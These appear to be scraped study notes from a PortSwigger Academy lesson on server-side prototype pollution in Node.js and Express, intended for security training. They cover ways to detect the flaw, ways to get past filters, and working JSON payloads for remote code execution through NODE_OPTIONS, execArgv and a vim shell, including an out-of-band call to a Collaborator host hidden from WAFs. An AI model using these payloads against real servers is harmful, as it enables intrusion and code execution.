---
title: "Server-side prototype pollution (Academy)"
author: PortSwigger
url: https://portswigger.net/web-security/prototype-pollution/server-side
date_published: n/a
date_scraped: 2026-12-23
platform: portswigger
disclosed_report: none
bounty: not stated
vuln_class: prototype-pollution
---

<!-- Raw scraped text below. Source material, never copied verbatim into skills. -->

# Server-side prototype pollution (SSPP)

Same fundamentals as CSPP, harder to detect/exploit. Challenges: no source-code access; no dev tools /
runtime object inspection; **the DoS problem** (polluting real properties often breaks app/server; easy
to cause DoS, dangerous in prod); **pollution persistence** (a server-side pollution lasts the entire
Node process lifetime, no refresh-to-reset).

## Detection via polluted property reflection
`for...in` loops iterate over inherited enumerable properties too (but NOT built-in non-enumerable
props set by native constructors). POST/PUT JSON endpoints that echo the updated object are prime:
```
POST /user/update ... {"user":"wiener","firstName":"Peter","__proto__":{"foo":"bar"}}
```
If vulnerable, response contains the injected `"foo":"bar"`. Update-user features are good gadget
hunting grounds (adding arbitrary props to your own user -> privilege escalation). Lab: privilege
escalation via SSPP.

## Detection WITHOUT reflection (non-destructive behavior-change probes)
Inject properties matching server config options and compare behavior before/after. All safe (can be
turned off by resetting to default):
- **Status code override** - Node `http-errors` `createError()` reads `status || statusCode` off the
  object. Pollute `status` with an obscure code in 400-599 (outside that range Node forces 500).
  Trigger an error, see if the status flips.
- **JSON spaces override** - Express `json spaces` option controls JSON indentation. Pollute
  `json spaces` and watch indentation change in any JSON response (view Burp RAW tab). Safe, doesn't
  need a reflected property. Fixed in Express >4.17.3/4.17.4 but unpatched servers remain.
- **Charset override** - `body-parser`'s `getCharset(req)` falls back to `''`. Put a UTF-7 string in a
  reflected property (`foo` -> `+AGYAbwBv-`), then pollute
  `__proto__["content-type"]="application/json; charset=utf-7"`. The UTF-7 decodes in the response.
  Works even when the real request Content-Type sets a charset, because Node's `_addHeaderLine()`
  drops a header if `dest[field]` is not undefined (and the inherited prototype property makes it
  defined), so the real header is dropped and the inherited one used.

Burp extension: **Server-Side Prototype Pollution Scanner** (BApp) automates source discovery.

## Bypassing input filters
Filters that strip `__proto__` are weak: obfuscate (non-recursive strip:
`__pro__proto__to__`), or use the `constructor.prototype` vector. Node `--disable-proto=delete` /
`=throw` can be bypassed via constructor too.

## RCE via SSPP
Many command-exec sinks in Node `child_process`, often invoked asynchronously to the polluting request
-> detect with an OAST (Collaborator) payload.
- `NODE_OPTIONS` env var = default CLI args for every new Node process; controllable via PP if
  undefined. Combined with a `shell` property, pollute to trigger Collaborator on child-process create:
```
"__proto__": { "shell":"node",
  "NODE_OPTIONS":"--inspect=YOUR-COLLAB-ID.oastify.com\"\".oastify\"\".com" }
```
  (escaped quotes obfuscate the host to dodge WAF scrapers)
- **child_process.fork()** takes an options object with `execArgv` (array of CLI args). If undefined,
  pollute it; `--eval` runs arbitrary JS, even loading modules:
  `"execArgv": ["--eval=require('<module>')"]`. Chain with `execSync()` -> full RCE. Lab: RCE via SSPP.
- **child_process.execSync()** - pollute both `shell` and `input` (input is written to child stdin and
  run). `shell` only takes an executable name, always runs with `-c`. node-as-shell is tricky (-c runs
  a syntax check). Text editors vim/ex work (accept stdin; need trailing `\n` for vim):
  `"shell":"vim", "input":":! <command>\n"`. Tools that don't read stdin: curl `-d @-`, or `xargs`.
  Lab (EXPERT): exfiltrating sensitive data via SSPP.
